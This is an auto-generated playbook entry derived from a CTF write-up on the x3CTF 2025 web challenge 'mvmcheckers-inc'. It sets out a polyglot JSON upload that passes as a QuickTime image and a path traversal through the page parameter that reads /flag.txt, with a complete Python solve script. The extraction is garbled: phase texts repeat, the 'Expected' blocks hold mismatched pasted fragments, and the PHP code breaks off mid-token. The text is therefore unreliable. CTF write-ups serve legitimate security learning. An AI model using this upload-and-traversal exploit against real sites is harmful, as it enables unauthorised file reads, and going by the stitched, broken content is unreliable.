# mvmcheckers-inc

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-89BF5445E9152031`
> Repository: siunam321/CTF-Writeups
> Original path: x3CTF-2025/Web/mvmcheckers-inc/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/x3CTF-2025/Web/mvmcheckers-inc/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `file_upload`
**Platform:** X 3 CTF 2025
**Difficulty:** 

## Description

Contributor: @siunam, @ensy.zip, @ozetta, @.twy 24 solves / 211 points Author: @joneswastaken Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Contributor: @siunam, @ensy.zip, @ozetta, @.twy 24 solves / 211 points Author: @joneswastaken Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for mvmcheckers-inc and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Exploitation
- Exploitation (command 2)

## Tools

python, file, foremost, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can view different pages, including: "Magicians", "Magician Administration", "Booking", and "About". Let's quickly walk through them. In page "Magicians", we can read different magicians' details: Nothing interesting. Page "Magician Administration": In here, we can add a magician with our specified name and image. Page "Booking": Nothing weird except the request path: /rebuild/?page=booking.json. Hmm... The page parameter looks interesting, maybe the backend is including

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:28:48(HKT)]
└> echo -n 'foooidsc' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:29:19(HKT)]
└> file -b image_file
Apple QuickTime image (fast start)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:06:58(HKT)]
└> file MVMCheckers-Inc.tar.gz 
MVMCheckers-Inc.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 614400
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:07:00(HKT)]
└> tar xvf MVMCheckers-Inc.tar.gz          
MVMCheckers-Inc/
MVMCheckers-Inc/docker-compose.yml
MVMCheckers-Inc/src/
MVMCheckers-Inc/src/booking.php
MVMCheckers-Inc/src/rebuild/
MVMCheckers-Inc/src/rebuild/index.php
[...]
MVMCheckers-Inc/Dockerfile
MVMCheckers-Inc/magicians-agency.iml
...
[...]
First off, what's our objective in this challenge? Where's the flag?

In `Dockerfile`, the `flag.txt` file is copied to path `/flag.txt`:

COPY flag.txt /flag.txt
...
Invalid page name ):";
    exit();
}
...
[...]
$pageString = file_get_contents("./$pageName");
$sanitized = str_replace("\\", "", $pageString);
$pageObject = json_decode($sanitized, flags: JSON_INVALID_UTF8_IGNORE);

if ($pageObject == null) {
    echo "This page does not exist ):";
    exit();
}
...
[...]
function interpret($se

### enumeration: Enumeration (command 2)

Index page: In here, we can view different pages, including: "Magicians", "Magician Administration", "Booking", and "About". Let's quickly walk through them. In page "Magicians", we can read different magicians' details: Nothing interesting. Page "Magician Administration": In here, we can add a magician with our specified name and image. Page "Booking": Nothing weird except the request path: /rebuild/?page=booking.json. Hmm... The page parameter looks interesting, maybe the backend is including

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:30:10(HKT)]
└> echo -n '{"AAidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|17:30:14(HKT)]
└> file -b image_file
JSON text data
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:06:58(HKT)]
└> file MVMCheckers-Inc.tar.gz 
MVMCheckers-Inc.tar.gz: gzip compressed data, from Unix, original size modulo 2^32 614400
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|16:07:00(HKT)]
└> tar xvf MVMCheckers-Inc.tar.gz          
MVMCheckers-Inc/
MVMCheckers-Inc/docker-compose.yml
MVMCheckers-Inc/src/
MVMCheckers-Inc/src/booking.php
MVMCheckers-Inc/src/rebuild/
MVMCheckers-Inc/src/rebuild/index.php
[...]
MVMCheckers-Inc/Dockerfile
MVMCheckers-Inc/magicians-agency.iml
...
[...]
First off, what's our objective in this challenge? Where's the flag?

In `Dockerfile`, the `flag.txt` file is copied to path `/flag.txt`:

COPY flag.txt /flag.txt
...
Invalid page name ):";
    exit();
}
...
[...]
$pageString = file_get_contents("./$pageName");
$sanitized = str_replace("\\", "", $pageString);
$pageObject = json_decode($sanitized, flags: JSON_INVALID_UTF8_IGNORE);

if ($pageObject == null) {
    echo "This page does not exist ):";
    exit();
}
...
[...]
function interpret($se

### exploitation: Exploitation

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script:

Documented artifact:
\{"Aidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)]
└> python3 solve.py
[*] Uploading polyglot JSON file...
[*] Retrieving the flag...
[+] Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 2)

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script:

```bash
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|19:47:26(HKT)]
└> echo -n '\{"Aidsc":"bar", "sections": [{"type": "link", "tag": "i", "value": "/flag.txt"}]}' > image_file
┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|19:47:31(HKT)]
└> file -b image_file
Apple QuickTime image (fast start)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)]
└> python3 solve.py
[*] Uploading polyglot JSON file...
[*] Retrieving the flag...
[+] Flag: <REDACTED_FLAG>

### exploitation: Exploitation (command 3)

To do so, we need to make the JSON file's syntax invalid using a \ character like this: Nice! We can now make it as a valid JSON file on the rebuild/index.php side, and as an image file on the file command side. Armed with above information, we can get the flag via: 1. Upload the above polyglot JSON file 2. Using path traversal vulnerability at rebuild/index.php to read the included flag file via the page GET parameter To automate the above steps, I've written the following Python solve script:

```python
#!/usr/bin/env python3
import requests
import random
import string
import re

class Solver:
    def __init__(self, baseUrl):
        self.baseUrl = baseUrl
        self.RANDOM_FILENAME = ''.join(random.choices(string.ascii_letters, k=10))
        self.QUICKTIME_IMAGE_MAGIC_NUMBER = 'idsc' # https://github.com/waviq/PHP/blob/master/Laravel-Orang1/public/filemanager/connectors/php/plugins/rsc/share/magic.mime#L672
        self.PAYLOAD = f'\\{{"A{self.QUICKTIME_IMAGE_MAGIC_NUMBER}":"bar","sections":[{{"type": "link", "tag": "i", "value": "/flag.txt"}}]}}'
        self.FLAG_REGEX = re.compile(r'(MVM{.*})')

    def upload(self):
        print('[*] Uploading polyglot JSON file...')
        
        data = { 'name': self.RANDOM_FILENAME }
        files = { 'magician': (self.RANDOM_FILENAME, self.PAYLOAD) }
        responseText = requests.post(f'{self.baseUrl}/administration.php', data=data, files=files).text
        if 'Magician successfully uploaded!' not in responseText:
            print('[-] Upload failed!')
            exit(0)

    def getFlag(self):
        print('[*] Retrieving the flag...')

        parameter = { 'page': f'../magicians/{self.RANDOM_FILENAME}.magic' }
        responseText = requests.get(f'{self.baseUrl}/rebuild/index.php', params=parameter).text
        flag = self.FLAG_REGEX.search(responseText).group(0)
        if flag is None:
            print('[-] Flag not found!')

        print(f'[+] Flag: {flag}')

    def solve(self):
        self.upload()
        self.getFlag()

if __name__ == '__main__':
    # baseUrl = 'http://localhost' # for local testing
    baseUrl = 'https://98ee1aac-3b5f-49c0-a2eb-883ae3eb4eb1.x3c.tf:31337'
    solver = Solver(baseUrl)

    solver.solve()
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/x3CTF-2025/web/mvmcheckers-inc)-[2025.01.27|20:01:53(HKT)]
└> python3 solve.py
[*] Uploading polyglot JSON file...
[*] Retrieving the flag...
[+] Flag: <REDACTED_FLAG>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `x3CTF-2025/Web/mvmcheckers-inc/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/x3CTF-2025/Web/mvmcheckers-inc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
